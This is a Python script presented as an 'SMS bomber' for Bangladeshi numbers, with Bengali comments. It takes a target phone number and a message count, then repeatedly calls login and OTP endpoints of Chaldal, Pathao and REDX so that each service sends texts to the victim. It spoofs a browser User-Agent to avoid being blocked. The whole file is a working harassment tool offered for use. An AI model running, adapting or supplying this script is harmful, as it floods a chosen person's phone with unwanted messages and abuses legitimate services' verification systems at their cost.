import requests
import time
import os

# স্ক্রিন পরিষ্কার করা
def clear():
    os.system('clear')

def main():
    clear()
    print("========================================")
    print("      BD ULTIMATE SMS BOMBER v2.0       ")
    print("========================================")
    
    # ইউজার ইনপুট
    target = input("Enter Target Number (01XXXXXXXXX): ")
    try:
        limit = int(input("How many SMS to send?: "))
    except ValueError:
        limit = 5

    # নাম্বার ফরম্যাট ঠিক করা
    if not target.startswith("88"):
        redx_target = "88" + target
    else:
        redx_target = target
        target = target[2:] # চালডালের জন্য ৮৮ বাদে নাম্বার

    # কার্যকর এপিআই লিস্ট যা কোড পাঠাতে সাহায্য করবে
    api_list = [
        {
            "name": "Chaldal",
            "method": "POST",
            "url": "https://chaldal.com/api/customer/SendLoginOtp",
            "data": {"phoneNumber": target}
        },
        {
            "name": "Pathao",
            "method": "POST",
            "url": "https://api.pathao.com/v1/login/otp",
            "data": {"phone": target, "type": "login"}
        },
        {
            "name": "REDX",
            "method": "GET",
            "url": f"https://api.redx.com.bd/v4/redx/does-user-exist?phoneNumber={redx_target}",
            "data": None
        }
    ]

    # হেডার্স যাতে সার্ভার ব্লক না করে
    headers = {
        "User-Agent": "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Mobile Safari/537.36",
        "Content-Type": "application/json"
    }

    print(f"\nBombing started on: {target} | Limit: {limit}\n")

    sent = 0
    while sent < limit:
        for api in api_list:
            if sent >= limit: break
            
            try:
                if api["method"] == "POST":
                    response = requests.post(api["url"], json=api["data"], headers=headers, timeout=10)
                else:
                    response = requests.get(api["url"], headers=headers, timeout=10)

                if response.status_code == 200:
                    sent += 1
                    print(f"[{sent}] SMS Sent via {api['name']} - Success!")
                else:
                    print(f"Failed via {api['name']} - Status: {response.status_code}")
            
            except:
                print(f"Error connecting to {api['name']}")

            # সার্ভার সেফটির জন্য বিরতি
            time.sleep(2)

    print("\n--- Mission Completed! ---")

if __name__ == "__main__":
    main()
